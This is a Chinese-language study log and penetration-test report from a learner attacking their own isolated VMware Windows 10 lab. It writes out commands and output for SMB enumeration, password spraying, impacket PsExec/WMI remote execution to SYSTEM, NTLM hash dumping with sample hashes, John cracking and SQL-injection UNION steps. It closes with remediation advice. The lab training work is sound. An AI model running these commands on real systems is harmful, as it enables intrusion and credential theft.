| Win10 靶机 | ✅ 6 GB 内存 / 4 vCPU |
| 清华 apt 源 | ✅ 已切换 |
| `zhhelp` 中文帮助工具 | ✅ 自建（172 条字典） |

### 2.3 阶段 1：信息收集（实战走通）

**文档**：`stage1-recon-notes.md`（7.4 KB）

| 步骤 | 命令 | 结果 |
|---|---|---|
| 主机发现 | `arp-scan -l` / `nmap -sn` | 找到 4 台设备 |
| 端口扫描（默认） | `nmap -sV -O` | 3 个开放端口 |
| 端口扫描（全量） | `nmap -p- --min-rate 1000 -T4` | **13 个开放端口**（发现默认扫描遗漏 10 个） |
| 服务版本 | `-sV` | RPC / NetBIOS / SMB |
| 系统识别 | `-O` | Windows 10 1709-22H2 |
| SMB 枚举 | `enum4linux-ng -A` | 主机名、工作组、SMB 签名状态 |
| 共享枚举 | `smbclient -L` | ADMIN$ / C$ / IPC$ |
| 权限表 | `smbmap` | 各共享读写权限 |

**关键发现**：

- SMB 签名 **enabled but not required** → 可 NTLM Relay
- 匿名枚举被拒绝（现代 Windows 默认）

### 2.4 凭据攻击（黑盒能力）

| 技能 | 状态 | 说明 |
|---|---|---|
| 密码喷洒 | ✅ | 自写 `spray.sh`，30 次尝试命中 `administrator:[lab-pass]` |
| 哈希导出 | ✅ | `secretsdump` 导出 5 个账户 NTLM 哈希 |
| 哈希破解 | ✅ | `john --format=NT` + 字典，5 次命中 |
| Pass-the-Hash | ✅ | 理解原理，未实操 |
| 密码策略规避 | ⚠️ | 知道要控制速率，未系统学 |

### 2.5 提权与远程执行

| 技能 | 状态 | 实际结果 |
|---|---|---|
| SMB 访问 C$/ADMIN$ | ✅ | RID 500 突破 UAC 过滤 |
| PsExec 提权 | ✅ | 拿到 `NT AUTHORITY\SYSTEM` |
| WMI 远程执行 | ✅ | `-codec gbk` 解决中文乱码 |
| 会话隔离绕过 | ✅ | `PsExec64 -i 1` 在用户桌面弹窗 |
| 计划任务持久化 | ⚠️ | 会创建，但 Session 0 限制 |

### 2.6 报告输出

**文档**：`pentest-report-win10-lab.md`（20.8 KB）

- 执行摘要、测试过程、风险汇总、修复建议、附录
- 真实命令与输出（含失败记录）
- 发现 6 项风险，按严重程度分级

### 2.7 12-12～12-13 更新

**网络协议与抓包**

- HTTP 请求/响应结构：`curl -v` 逐行拆解（请求行、头、空行、正文、状态码）
- TCP 三次握手：SYN → SYN+ACK → ACK，用 tcpdump 抓真实包
- 半开扫描原理：`-sS` 发 SYN 后回 RST（`[S] [S.] [R]`）；`-sT` 完成握手（`[S] [S.] [.] [R.]`）

**Web 入门（sqli-labs Less-1~4）**

| 关卡 | 后台 SQL | 闭合 | 结果 |
|---|---|---|---|
| Less-1 | `id='1'` | `1'` | union 拖出 8 个用户 |
| Less-2 | `id=1` | 无需引号 | 同上 |
| Less-3 | `id=('1')` | `1')` | 同上 |
| Less-4 | `id=("1")` | `1")` | 同上 |

流程：判断闭合 → `order by` 数列 → `union select` 找回显 → `database()/version()` → `information_schema` → 拖 `users` 表。

**工具与环境**

- 补齐 bettercap / chisel / jwt_tool / seclists
- 自写 `urlreq` / `urlenc`：自动 URL 编码，不用手打 `%20`
- 靶机 DHCP 地址变化：`.130` → `.133`（MAC 相同，重启后先用 `nmap -sn` 确认）

---

## 三、技能矩阵

| 领域 | 掌握 | 部分掌握 | 未学 |
|---|---|---|---|
| **Linux 命令** | 文件/文本/管道/循环 | 权限、进程、网络配置 | 内核、systemd 深入 |
| **网络协议** | TCP/UDP/ICMP/ARP 概念 | SMB/NTLM 机制 | Kerberos、AD |
| **信息收集** | nmap/arp-scan/enum4linux | SMB 深度枚举 | 域环境收集 |
| **Web 安全** | HTTP 基础、SQLi 手工 UNION | 闭合判断、information_schema | 盲注/报错注入、XSS、上传、反序列化 |
| **漏洞利用** | 使用现成工具 | 原理理解 | 漏洞挖掘、EXP 编写 |
| **密码攻击** | 喷洒、哈希破解 | 字典制作 | Relay、Kerberoasting |
| **后渗透** | PsExec、WMI | 持久化 | 横向移动、域渗透 |
| **报告** | 完整报告 | 风险量化 | 商业报告规范 |

---

## 四、实战时间线

| 日期 | 事件 | 成果 |
|---|---|---|
| 12-04 | 开始学 Linux 命令 | 第一份问题：`wc -l` 报错（后确认是 `-1`） |
| 12-05 | 文本处理、for 循环 | 理解 `$()`、管道、heredoc |
| 12-07 | 配置环境 | fcitx5、字体、8vCPU/12GB/4GB swap |
| 12-08 | 阶段 1 实战 | 扫描 Win10：13 端口、SMB 枚举 |
| 12-09 | 提权实战 | RID 500 突破、SYSTEM 权限、哈希导出 |
| 12-10 | 黑盒攻击 | 喷洒命中、target 留痕（文件 + 弹窗） |
| 12-11 | 报告输出 | 完整渗透测试报告 |
| 12-12 | HTTP + SQL 注入入门 | sqli-labs Less-1~4，四种闭合方式拖库 |
| 12-13 | TCP 与抓包 | 三次握手、-sS/-sT 对比、靶机 IP 变更 `.133` |

---

## 五、学习产出清单

### 5.1 文档

| 文件 | 大小 | 内容 |
|---|---|---|
| `linux-cli-training.md` | 77.7 KB | Linux 命令主线教材（25 章） |
| `Kali学习方案.md` | 20.6 KB | 8 阶段路线图 + 附录 A-D |
| `exercise-task6.md` | 10.1 KB | 任务 6 的 16 道练习 |
| `stage1-recon-notes.md` | 7.4 KB | 阶段 1 实战笔记 |
| `smbclient-cheatsheet.md` | 5.7 KB | SMB 中文速查表 |
| `zhhelp-usage.md` | 3.7 KB | 中文帮助工具说明 |
| `pentest-report-win10-lab.md` | 20.8 KB | 渗透测试报告 |

### 5.2 Kali 上的脚本与数据

```
~/practice/
├── spray.sh          密码喷洒脚本（自写）
├── users.txt         用户字典
├── passes.txt        密码字典
├── hits.txt          命中记录
├── access.log        日志分析练习数据
├── genlog.sh         日志生成脚本
└── nmap-win10.*      nmap 扫描结果（3 种格式）
```

### 5.3 靶机上的实验痕迹

| 位置 | 内容 |
|---|---|
| `C:\Users\inception\Desktop\pentest_test.txt` | 测试文件 |
| `C:\popup.ps1` / `C:\popup.bat` | 弹窗脚本 |
| `C:\Windows\Temp\PsExec64.exe` | 上传的工具 |
| 计划任务 | PopupAuto（可删除） |

---

## 六、薄弱点与遗留问题

| # | 问题 | 影响 | 建议 |
|---|---|---|---|
| 1 | **任务 7-12 未系统学** | 权限、进程、包管理、网络命令不熟 | 补完手册后 1/3 |
| 2 | **练习 16 题只做了一部分** | 统计能力不够熟练 | 完成 `exercise-task6.md` |
| 3 | **Web 刚入门** | 只会 UNION 型，盲注/报错注入未学 | 继续 Less-5~10 + upload-labs |
| 4 | **漏洞原理（部分）** | SQLi 原理已懂，XSS/上传/反序列化未学 | 按阶段 4 六周推进 |
| 5 | **英文工具文档阅读慢** | 依赖 zhhelp/翻译 | 每天读一段 man/help |
| 6 | **字典制作经验少** | 破解效率低 | 学 crunch/cupp |
| 7 | **不会写 EXP** | 阶段 3 上限低 | 从简单 CVE 复现开始 |


---
<a id="pentest-report"></a>

## 2.渗透测试报告

> **免责声明**
>
> 本文所有操作均在**隔离的 VMware 实验环境**中进行，目标为自行搭建的虚拟机，未涉及任何第三方系统。
> 文中凭据、哈希仅用于实验室环境。请勿将技术用于未授权的测试。

本次测试采用**灰盒**方式：已知目标管理员密码，验证从"拿到凭据"到"完全控制"的完整路径。

### 2.1 环境

| 角色 | 地址 | 说明 |
|---|---|---|
| 攻击机 | 192.168.128.128 | Kali Linux 2026.2 |
| 靶机 | 192.168.128.130 | Windows 10 家庭中文版 22H2 |
| 网关 | 192.168.128.2 | VMware NAT |

**已知凭据**

| 账户 | 密码 | 权限 |
|---|---|---|
| `inception` | [lab-pass] | Administrators 组成员 |
| `administrator` | `kali` | 内置管理员（RID 500） |

> 靶机最初由 DHCP 分配，IP 会变（`.130` → `.139` → `.133`），每次复现前先用 `nmap -sn 192.168.128.0/24` 确认地址。

### 2.2 主机发现

先用 `arp-scan` 确认同网段资产：

```bash
sudo arp-scan -l -O /usr/share/arp-scan/ieee-oui.txt
```

![arp-scan 主机发现](./images/win10-pentest/01_arpscan.png)

可以看到 4 台设备：

- `.1` — VMnet8 宿主网卡
- `.2` — NAT 网关
- `.130` — 靶机（MAC `00:0c:29:ae:89:2d`，VMware 虚拟机）
- `.254` — VMware DHCP

**MAC 前缀 `00:0C:29` = VMware 虚拟机**，可以直接判断这是虚拟化目标。

### 2.3 端口扫描

#### 2.3.1 先扫常见端口

```bash
sudo nmap -p 21,22,80,135,139,443,445,3389 192.168.128.130
```

![常见端口扫描](./images/win10-pentest/03_nmap_ports.png)

发现 `135/139/445` 开放——典型的 Windows RPC/NetBIOS/SMB 三件套。

#### 2.3.2 全端口扫描（关键）

```bash
sudo nmap -p- --min-rate 1000 -T4 192.168.128.130
```

![全端口扫描](./images/win10-pentest/04_nmap_full.png)

全端口扫描发现 **14 个开放端口**，比默认扫描多出一批：

| 端口 | 服务 |
|---|---|
| 135 | msrpc |
| 139 | netbios-ssn |
| 445 | microsoft-ds（SMB） |
| 5040 | CDPSvc（设备连接平台） |
| 7680 | Delivery Optimization |
| 49664-49671 | 动态 RPC 端点 |
| 65080 | 未知 |

> **教训**：默认 nmap 只扫 1000 个常用端口，会遗漏非标准服务。正式测试应先 `-p-` 全扫。

### 2.4 服务与系统识别

```bash
sudo nmap -sV -O 192.168.128.130
```

![服务与版本识别](./images/win10-pentest/05_nmap_sv.png)

识别结果：

- **操作系统**：Windows 10 1709 - 22H2
- 135：Microsoft Windows RPC
- 139：Microsoft Windows netbios-ssn
- 445：microsoft-ds（SMB）

攻击面已经明确：**没有 Web、没有 SSH、没有 RDP（Home 版不支持），只能从 SMB 方向打。**

### 2.5 SMB 枚举

#### 2.5.1 enum4linux-ng 全量枚举

```bash
sudo enum4linux-ng -A 192.168.128.130 -u inception -p [lab-pass]
```

![enum4linux-ng 枚举](./images/win10-pentest/06_enum4linux.png)

关键信息：

- 主机名 `汐月潮`、工作组 `WORKGROUP`（非域）
- 共享：`ADMIN$`、`C$`、`IPC$`
- 对 `inception`：`ADMIN$`/`C$` 均为 **DENIED**

#### 2.5.2 列出共享

```bash
smbclient -L //192.168.128.130 -U 'inception%[lab-pass]'
```

![smbclient 列共享](./images/win10-pentest/07_smbclient_list.png)

#### 2.5.3 共享权限

```bash
smbmap -H 192.168.128.130 -u inception -p [lab-pass]
```

![smbmap 权限](./images/win10-pentest/08_smbmap.png)

#### 2.5.4 SMB 签名检测（关键发现）

```bash
sudo nmap -p 445 --script smb2-security-mode 192.168.128.130
```

![SMB 签名检测](./images/win10-pentest/18_smbsigning.png)

```
Message signing enabled but not required
```

**签名不强制 = 存在 NTLM Relay 风险。**

### 2.6 权限验证：被 UAC 远程过滤拦住

用 `inception` 访问 C 盘：

```bash
smbclient "//192.168.128.130/C\$" -U 'inception%[lab-pass]' -c 'ls'
```

![inception 被拒绝](./images/win10-pentest/09_c_denied.png)

```
tree connect failed: NT_STATUS_ACCESS_DENIED
```

但 `inception` **确实在 Administrators 组里**（靶机上 `net localgroup administrators` 可见）。

**原因**：Windows 的远程 UAC 令牌过滤（`LocalAccountTokenFilterPolicy=0` 默认值）——本地账户从网络登录时，管理员令牌会被降级为普通用户，无法访问管理共享。

这是微软的安全默认设计。

### 2.7 绕过：使用 RID 500

Windows 默认豁免**内置 Administrator（RID 500）**的令牌过滤。

```bash
smbclient "//192.168.128.130/C\$" -U 'administrator%kali' -c 'ls'
```

![administrator 成功访问 C 盘](./images/win10-pentest/10_c_success.png)

成功列出 C 盘根目录：`$Recycle.Bin`、`Program Files`、`Windows`、`Users`、`pagefile.sys` 等。

> **同一条命令、同一个组，只换账户类型，结果完全不同。**

### 2.8 提权到 SYSTEM

#### 2.8.1 PsExec

```bash
timeout 30 impacket-psexec 'administrator:[lab-pass]@192.168.128.130' 'whoami'
```

![PsExec 提权](./images/win10-pentest/11_psexec.png)

```
[*] Requesting shares on 192.168.128.130.....
[*] Found writable share ADMIN$
[*] Uploading file ...
[*] Creating service ...
[*] Starting service ...
nt authority\system
```

拿到 **`NT AUTHORITY\SYSTEM`**，高于 Administrator。

#### 2.8.2 WMI（不落地文件）

```bash
impacket-wmiexec -codec gbk 'administrator:[lab-pass]@192.168.128.130' 'whoami'
```

![wmiexec 执行](./images/win10-pentest/12_wmiexec.png)

`-codec gbk` 解决目标代码页 936（GBK）导致的输出乱码。

### 2.9 凭据导出与破解

#### 2.9.1 secretsdump 导出哈希

```bash
impacket-secretsdump 'administrator:[lab-pass]@192.168.128.130'
```

![secretsdump 导出哈希](./images/win10-pentest/13_secretsdump.png)

导出 5 个本地账户的 NTLM 哈希：

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fc9417a516bcedc3a39a05a108eda4f6:::
inception:1001:aad3b435b51404eeaad3b435b51404ee:2f4fc5c11f995b0a718ce9334213105c:::
```

前一段 `aad3b435...` 是空 LM 哈希，后一段才是真正的 NTLM 哈希。

#### 2.9.2 john 离线破解

```bash
john --format=NT --wordlist=/tmp/words.txt /tmp/h.txt
```

![john 破解](./images/win10-pentest/14_john.png)

```
kali             (administrator)
```

密码在字典第 5 位命中。

### 2.10 留痕验证

#### 2.10.1 写入测试文件

```bash
impacket-wmiexec -codec gbk 'administrator:[lab-pass]@192.168.128.130' \
  'cmd /c echo Pentest-Test-File 2026-12-13 > C:\Users\inception\Desktop\pentest_test.txt'
```

![写入测试文件](./images/win10-pentest/15_testfile.png)

桌面上出现了 `pentest test.txt`：

![靶机桌面](./images/win10-pentest/16_desktop_testfile.png)

#### 2.10.2 弹窗（Session 0 的坑）

直接 `wmiexec` 调 PowerShell MessageBox **不会显示**——因为远程执行落在 **Session 0（服务会话）**，而桌面是 Session 1。

正确做法是用 PsExec 的 `-i` 参数指定交互会话：

```bash
impacket-wmiexec -codec gbk 'administrator:[lab-pass]@192.168.128.130' \
  'C:\Windows\Temp\PsExec64.exe -accepteula -i 1 -s C:\popup.bat'
```

![弹窗成功](./images/win10-pentest/17_popup.png)

**编码问题**：`popup.ps1` 必须以 **UTF-8 with BOM** 写入，否则 PowerShell 5.1 按 GBK 解析，中文会乱码。

```powershell
$enc = New-Object System.Text.UTF8Encoding($true)   # 带 BOM
[IO.File]::WriteAllText("C:\popup.ps1", $content, $enc)
```

### 2.11 风险汇总

| 编号 | 风险 | 等级 | 说明 |
|---|---|---|---|
| R-01 | RID 500 启用且密码弱 | 🔴 严重 | 可直接远程获取 SYSTEM |
| R-02 | SMB 签名未强制 | 🟠 高 | 可 NTLM Relay |
| R-03 | 管理员密码可字典破解 | 🟠 高 | 密码泄露即失守 |
| R-04 | SMB/RPC 端口无网络限制 | 🟡 中 | 攻击面暴露 |
| R-05 | 无登录失败审计告警 | 🟡 中 | 攻击难以发现 |

### 2.12 修复建议

1. **禁用内置 Administrator**：`net user administrator /active:no`
2. **保持 UAC 远程过滤**：确认 `LocalAccountTokenFilterPolicy = 0`
3. **强制 SMB 签名**：组策略开启 "Digitally sign communications (always)"
4. **强密码 + LAPS**：本地管理员密码随机化
5. **网络分段**：SMB/RPC 仅对管理网段开放
6. **审计告警**：4625（登录失败）、7045（服务创建）、1102（日志清空）

### 2.13 复盘

**学到的三件事**

1. **端口扫描要全量**：默认 1000 端口会漏服务
2. **本地管理员 ≠ 远程管理员**：UAC 令牌过滤是真实存在的墙
3. **RID 500 是特权账户**：渗透中优先目标

**踩过的三个坑**

| 坑 | 现象 | 解决 |
|---|---|---|
| IP 变化 | 靶机 IP 从 .130 变 .139 | `netsh` 设为静态 |
| Session 0 隔离 | 弹窗命令成功但看不到 | `PsExec64 -i 1` |
| PowerShell 编码 | 弹窗中文乱码 | ps1 加 UTF-8 BOM |
